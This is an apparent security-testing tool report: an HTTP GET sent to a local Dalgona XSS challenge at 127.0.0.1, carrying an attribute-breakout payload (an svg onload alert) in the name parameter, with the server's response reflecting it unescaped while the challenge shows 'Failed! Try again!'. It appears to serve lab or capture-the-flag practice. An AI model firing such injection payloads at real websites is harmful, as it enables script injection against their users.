# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_input_breakout_svg_xss
- **Call ID**: 3JCuWblHQeSRjn7g57krRj76SxT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=""><svg/onload=alert('XSS')>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32847/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32847/page)
[info] request packet (230 bytes):
GET /page?name=%22%22%3E%3Csvg%2Fonload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32847 is open
[info] dns: 206ns, connect: 202.159µs, server: 195.936837ms, total: 197.231639ms
[info] response: HTTP/1.0 200 OK (body size: 923)
[info] response packet [size:1078] saved to /home/djx/yakit-projects/temp/http-response-1411394835.txt
[info] response packet (1078 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 01:43:23 GMT
Content-Length: 923


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss3.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="""><svg/onload=alert('XSS')>">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
